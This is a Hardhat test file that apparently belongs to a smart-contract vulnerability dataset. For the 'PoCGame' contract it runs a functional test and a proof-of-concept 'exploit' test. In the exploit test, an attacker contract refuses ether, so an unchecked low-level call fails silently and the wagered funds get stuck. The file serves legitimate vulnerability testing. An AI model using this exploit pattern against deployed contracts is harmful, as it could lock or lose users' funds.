const fs = require("fs");
const path = require("path");
const { expect } = require("chai");
const { ethers, network } = require("hardhat");

describe("PoCGame unchecked_low_level_calls", function () {
  const ARTIFACT = path.join(
    __dirname,
    "../../artifacts/contracts/dataset/unchecked_low_level_calls/0x07f7ecb66d788ab01dc93b9b71a88401de7d0f2e.sol/PoCGame.json"
  );

  function loadGameFactory() {
    const json = JSON.parse(fs.readFileSync(ARTIFACT));
    return ethers.getContractFactory(json.abi, json.bytecode);
  }

  const betLimit = ethers.parseEther("0.01");

  it("functional check", async function () {
    const [owner, victim, whale] = await ethers.getSigners();

    const F = await loadGameFactory();
    // whale is a normal EOA -> the low-level call succeeds on both the
    // original and any fixed contract, so this honest-path test passes on both.
    const game = await F.connect(owner).deploy(whale.address, betLimit);
    await game.waitForDeployment();

    // Required configuration for the game to work at all:
    // - must be opened to the public (wager/play are gated on it)
    // - difficulty must be set (default 0 causes a division-by-zero revert)
    await (await game.connect(owner).OpenToThePublic()).wait();
    await (await game.connect(owner).AdjustDifficulty(1)).wait(); // deterministic: player always "loses"

    const gameAddr = await game.getAddress();

    // Honest user deposits a wager.
    const balBeforeWager = await ethers.provider.getBalance(gameAddr);
    await (await game.connect(victim).wager({ value: betLimit })).wait();
    const balAfterWager = await ethers.provider.getBalance(gameAddr);

    expect(await game.hasPlayerWagered(victim.address)).to.equal(true);
    expect(balAfterWager - balBeforeWager).to.equal(betLimit);

    // User plays; with difficulty = 1 the game routes half the bet to the whale.
    const whaleBefore = await ethers.provider.getBalance(whale.address);
    await expect(game.connect(victim).play()).to.not.be.reverted;
    const whaleAfter = await ethers.provider.getBalance(whale.address);

    // Funds moved as expected: whale (EOA) received betLimit/2, player state cleared.
    expect(whaleAfter - whaleBefore).to.equal(betLimit / 2n);
    expect(await ethers.provider.getBalance(gameAddr)).to.equal(betLimit - betLimit / 2n);
    expect(await game.hasPlayerWagered(victim.address)).to.equal(false);
  });

  it("exploit", async function () {
    const [owner, victim] = await ethers.getSigners();

    // Deploy the malicious "whale" that cannot receive ether.
    const AF = await ethers.getContractFactory(
      "contracts/llm/0x07f7ecb66d788ab01dc93b9b71a88401de7d0f2e_attack.sol:PoCGameAttack"
    );
    const attacker = await AF.connect(owner).deploy();
    await attacker.waitForDeployment();
    const attackerAddr = await attacker.getAddress();

    const F = await loadGameFactory();
    const game = await F.connect(owner).deploy(attackerAddr, betLimit);
    await game.waitForDeployment();
    const gameAddr = await game.getAddress();
    await attacker.setGame(gameAddr);

    await (await game.connect(owner).OpenToThePublic()).wait();
    await (await game.connect(owner).AdjustDifficulty(1)).wait(); // player always loses

    // Victim wagers real ether.
    await (await game.connect(victim).wager({ value: betLimit })).wait();
    expect(await ethers.provider.getBalance(gameAddr)).to.equal(betLimit);

    // Victim plays and loses. The game tries to forward betLimit/2 to the whale
    // via an UNCHECKED low-level call. The whale (attacker) rejects the ether.
    //
    // VULNERABLE contract: the failed call is ignored, play() succeeds, the
    //   funds are silently stuck in the game and the attacker got nothing
    //   delivered yet the game recorded a "donation" -> funds effectively lost.
    // FIXED contract (require on the call): play() reverts here.
    await expect(game.connect(victim).play()).to.not.be.reverted;

    // Proof the exploit worked on the vulnerable contract:
    //  - the low-level call silently failed (attacker received no ether),
    //  - yet the transaction did NOT revert and the funds are stuck in the game.
    expect(await ethers.provider.getBalance(attackerAddr)).to.equal(0n);
    expect(await ethers.provider.getBalance(gameAddr)).to.equal(betLimit);
    // The game lies about having donated the funds.
    expect(await game.hasPlayerWagered(victim.address)).to.equal(false);
  });
});
